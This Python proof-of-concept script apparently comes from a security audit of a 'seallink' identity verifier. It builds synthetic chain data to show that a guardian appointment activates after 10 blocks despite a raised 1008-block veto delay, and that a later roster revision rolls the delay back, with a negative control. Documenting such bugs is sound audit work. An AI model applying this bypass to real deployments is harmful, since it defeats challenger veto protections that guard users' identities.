#!/usr/bin/env python3
"""PoC for H-32 [HIGH — Class I Confirmed Impl + Spec Exploit]:
In tools/seallink_verifier.py L10324-10332, when a 0x0f GuardianRoster transition raises
`effective_delay_blocks` (e.g., from origin.appointment_delay_blocks=10 up to 1008 to
widen the challenger veto window 100x), `active_roster["appointment_delay_blocks"]`
copies the OLD `active_roster["appointment_delay_blocks"]` (10) instead of updating to
`rp["effective_delay_blocks"]` (1008)!

Consequently, on unmodified bff37882:
  1. Positive Exploit A (100x Challenger Veto Bypass on 0x0d -> 0x0e):
     Inside Rev 2 (effective_delay_blocks = 1008), a Rev-2 0x0d appointment with
     `effective_delay_blocks = pending_policy.delay_blocks = 10` passes L9988 (`10 < 10` is False!)
     and activates via 0x0e after only 10 blocks (`slots[1].state == "active"`)!
  2. Positive Exploit B (0x0f Rev 3 Delay Rollback):
     A subsequent Rev-3 0x0f roster transition at L10272 ALSO passes with
     `effective_delay_blocks = 10 < 1008`!
  3. Negative Control:
     A Rev-2 0x0d appointment with `effective_delay_blocks = 9` (< origin's 10) IS rejected
     (`slots[1].state == "contested_burned"`).

Spec citations:
  - spec/SPEC-04-origin-and-guardianship.md §3.2(3) (L94), §3.4(2) (L121), §3.5(4) (L161)
Impl citations:
  - tools/seallink_verifier.py L9987-9988, L10272, L10331
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "300602010102010101"


def kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h32:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(label: str) -> str:
    return sl.sha256(f"poc-h32:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def make_chain(tip_h: int = 750500, now: int = 1770000000) -> dict[str, Any]:
    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": ftx,
        "_fund_k": fk,
    }


def w_in(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None, version: int | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_in(ch)],
        "outputs": outs,
    }
    if version is not None:
        tx["version"] = version
    ch["txs"][txid] = tx


def add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int, upd_h: int) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema must be enabled"
    ch = make_chain(tip_h=750500)
    ki_o, ki_cred = kp("iss-o"), kp("iss-cred")
    kw_o, kg1_o, kg1_gr, kg2_o, kg2_gr, kg2_s = kp("ward-o"), kp("g1-o"), kp("g1-gr"), kp("g2-o"), kp("g2-gr"), kp("g2-s")
    kd, ka, kc, k_bs, k_ss = kp("disp"), kp("arb"), kp("chal"), kp("bseal"), kp("sseal")

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, first_h=748000, upd_h=748100)

    g1_reg = {"txid": h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    add_name(ch, "id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_gr["xonly"]}}, first_h=748000, upd_h=748100)

    g2_reg = {"txid": h32("g2-fu"), "vout": 0}
    g2_pin = {"name": "id/g2", "owner_policy": kg2_o["owner_pol"], "registration": g2_reg}
    add_name(ch, "id/g2", g2_reg, kg2_o["owner_pol"], {"link": {"grant": kg2_gr["xonly"]}}, first_h=748000, upd_h=748100)

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    bseal_tx, sseal_tx, ros_tx, vac_tx, rseal_tx = h32("bseal"), h32("sseal"), h32("ros"), h32("vac"), h32("rseal")
    add_tx(ch, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch, vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    q_one = {"den": 1, "min": 1, "num": 1}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/ward1", "intended_owner_policy": kw_o["owner_pol"]},
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 10,
            "arbiter_pk": ka["pk33"],
            "challenger_pk": kc["pk33"],
            "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(h32("g1-disc"), g1_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "agent",
        "request_sha256": h32("req-w"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kw_o["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    w_reg = {"txid": h32("w-fu"), "vout": 0}
    w_bnd = {
        "binding_mode": "initial", "genesis": GENESIS, "name": "id/ward1", "network": "main",
        "origin_id": oid, "owner_policy": kw_o["owner_pol"], "registration": w_reg, "seq": 1,
        "type": "seallink-name-binding/1",
    }
    w_bind_tx = h32("w-bind")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = w_bind_tx
    add_tx(ch, w_bind_tx, 748500, {}, inputs=[w_in(ch, bseal_tx, 0, key_info=k_bs)], opreturn_hex=sl.encode_opreturn(0x0c, sl.object_id(w_bnd), reg_txid_hex=w_reg["txid"], reg_vout=0).hex())
    add_name(ch, "id/ward1", w_reg, kw_o["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600)

    # Rev 2 (0x0f) raises effective_delay_blocks from 10 -> 1008 at h=748800 (eff_h = 749808)
    rev2_p = {
        "arbiter_pk": ka["pk33"],
        "challenger_pk": kc["pk33"],
        "disposer_pk": kd["pk33"],
        "effective_delay_blocks": 1008,
        "genesis": GENESIS,
        "issuer": iss_role_pin,
        "network": "main",
        "next_roster_policy": vac_pol,
        "next_roster_vout": 1,
        "origin_id": oid,
        "prev_revision": 1,
        "prev_roster_outpoint": {"txid": ros_tx, "vout": 0},
        "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
        "revision": 2,
        "revision_size": 1,
        "slots": [{"action": "new_vacant", "new_vacant_policy": vac_pol, "new_vacant_vout": 2, "slot": 1}],
        "type": "seallink-guardian-roster/1",
    }
    rev2_env = sl.sign_envelope(rev2_p, [ki_cred["sk"]])
    rev2_tx = h32("ros-rev2")
    ch["txs"][ros_tx]["outputs"]["0"]["spent_by_txid"] = rev2_tx
    add_tx(
        ch, rev2_tx, 748800,
        {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}, "2": {"script_pubkey_hex": vac_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": ros_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0f, sl.content_addr(rev2_env)).hex(),
    )

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=sv.ALL_OPTIONAL_MODULES)

    def run_0x0d_with_delay(delay_val: int, label: str) -> dict[str, Any]:
        ch_t = copy.deepcopy(ch)
        pend_pol = {
            "delay_blocks": delay_val,
            "keys": {"challenger": kc["pk33"], "disposer": kd["pk33"], "guardian": kg2_s["pk33"]},
            "kind": "branch",
            "template": "guardian_slot_pending",
        }
        pend_spk_b, pend_ws = sl.compile_script_policy(pend_pol)
        assert pend_ws is not None
        act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], kg2_s["pk33"])}
        act_spk = sl.compile_script_policy(act_pol)[0].hex()
        g2_rec_p = {
            "activation_mode": "appointed",
            "active_policy": act_pol,
            "effective_delay_blocks": delay_val,
            "genesis": GENESIS,
            "guardian": g2_pin,
            "issuer": iss_role_pin,
            "network": "main",
            "origin_id": oid,
            "pending_policy": pend_pol,
            "pending_vout": 1,
            "prev_outpoint": {"txid": rev2_tx, "vout": 2},
            "revision": 2,
            "slot": 1,
            "term": {"mode": "indefinite"},
            "type": "seallink-guardian/1",
        }
        g2_rec_env = sl.sign_envelope(g2_rec_p, [ki_cred["sk"]])
        g2_id = sl.object_id(g2_rec_p)
        g2_as_p = {
            "expires_at": ch_t["block_times"]["749820"] + 3600, "genesis": GENESIS,
            "issued_at": ch_t["block_times"]["749820"] - 60, "network": "main",
            "nonce": h32(f"g2-as-{label}"), "party_id": "g2", "party_name": "id/g2",
            "party_role": "guardian", "target_id": g2_id, "target_type": "seallink-guardian/1",
            "type": "seallink-assent/1",
        }
        g2_as_env = sl.sign_envelope(g2_as_p, [kg2_gr["sk"]])
        ga_tx = h32(f"g2-as-0x01-{label}")
        add_tx(ch_t, ga_tx, 749820, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(g2_as_env)).hex())

        app_tx = h32(f"g2-0x0d-{label}")
        act_tx = h32(f"g2-0x0e-{label}")
        ch_t["txs"][rev2_tx]["outputs"]["2"]["spent_by_txid"] = app_tx
        add_tx(
            ch_t, app_tx, 749820,
            {"1": {"script_pubkey_hex": pend_spk_b.hex(), "value_sat": 1000, "spent_by_txid": act_tx}},
            inputs=[{"prev_txid": rev2_tx, "prev_vout": 2, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
            opreturn_hex=sl.encode_opreturn(0x0d, sl.content_addr(g2_rec_env)).hex(),
        )
        csv_in = sv.make_guardian_csv_input(app_tx, 1, pend_pol, sequence=delay_val)
        add_tx(
            ch_t, act_tx, 749820 + delay_val,
            {"0": {"script_pubkey_hex": act_spk, "value_sat": 1000}, "1": {"script_pubkey_hex": sl.encode_opreturn(0x0e, g2_id).hex(), "value_sat": 0}},
            inputs=[csv_in],
            version=2,
        )
        ob_t = {
            "guardian_assent_anchors": {g2_id: ga_tx},
            "guardian_assents": [g2_as_env],
            "guardian_records": [g2_rec_env],
            "name_binding": w_bnd,
            "name_binding_txid": w_bind_tx,
            "origin": orig_env,
            "origin_anchor_txid": orig_atx,
            "roster_records": [rev2_env],
        }
        st, err = v.verify_origin_and_status(ob_t, clean_ch(ch_t))
        assert err is None and st is not None, (label, st, err)
        return st

    # POSITIVE EXPLOIT A: Rev-2 raised effective_delay_blocks=1008, yet Rev-2 0x0d->0x0e
    # activates in ONLY 10 blocks (100x faster, bypassing challenger veto window!)
    st_exp = run_0x0d_with_delay(10, "bypass-10")
    assert st_exp["roster"]["revision"] == 2
    assert st_exp["slots"][1]["state"] == "active" and st_exp["slots"][1]["guardian_name"] == "id/g2", st_exp["slots"][1]
    print("PASS [Class-I exploit-A]: Rev-2 0x0d->0x0e bypasses Rev-2's raised effective_delay_blocks=1008 and activates in 10 blocks -> state=active!")

    # POSITIVE EXPLOIT B: Rev-3 0x0f ALSO drops effective_delay_blocks back down from 1008 to 10 (L10272 + L10331)!
    ch_r3 = copy.deepcopy(ch)
    rev3_p = {
        "arbiter_pk": ka["pk33"], "challenger_pk": kc["pk33"], "disposer_pk": kd["pk33"],
        "effective_delay_blocks": 10, "genesis": GENESIS, "issuer": iss_role_pin, "network": "main",
        "next_roster_policy": vac_pol, "next_roster_vout": 1, "origin_id": oid,
        "prev_revision": 2, "prev_roster_outpoint": {"txid": rev2_tx, "vout": 1},
        "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
        "revision": 3, "revision_size": 1,
        "slots": [{"action": "new_vacant", "new_vacant_policy": vac_pol, "new_vacant_vout": 2, "slot": 1}],
        "type": "seallink-guardian-roster/1",
    }
    rev3_env = sl.sign_envelope(rev3_p, [ki_cred["sk"]])
    rev3_tx = h32("ros-rev3")
    ch_r3["txs"][rev2_tx]["outputs"]["1"]["spent_by_txid"] = rev3_tx
    add_tx(
        ch_r3, rev3_tx, 749820,
        {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}, "2": {"script_pubkey_hex": vac_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": rev2_tx, "prev_vout": 1, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0f, sl.content_addr(rev3_env)).hex(),
    )
    ob_r3 = {
        "name_binding": w_bnd, "name_binding_txid": w_bind_tx, "origin": orig_env,
        "origin_anchor_txid": orig_atx, "roster_records": [rev2_env, rev3_env],
    }
    st_r3, err_r3 = v.verify_origin_and_status(ob_r3, clean_ch(ch_r3))
    assert err_r3 is None and st_r3 is not None and st_r3["roster"]["revision"] == 3, (st_r3, err_r3)
    print("PASS [Class-I exploit-B]: Rev-3 0x0f drops effective_delay_blocks back down from 1008 -> 10 -> ADMIT (revision=3)!")

    # NEGATIVE CONTROL: delay=9 (< origin.appointment_delay_blocks=10) IS rejected as contested_burned!
    st_ctrl = run_0x0d_with_delay(9, "below-orig-9")
    assert st_ctrl["slots"][1]["state"] == "contested_burned", st_ctrl["slots"][1]
    print("PASS [negative-control]: Rev-2 0x0d with delay=9 (< origin's 10) properly rejected -> state=contested_burned")


if __name__ == "__main__":
    main()
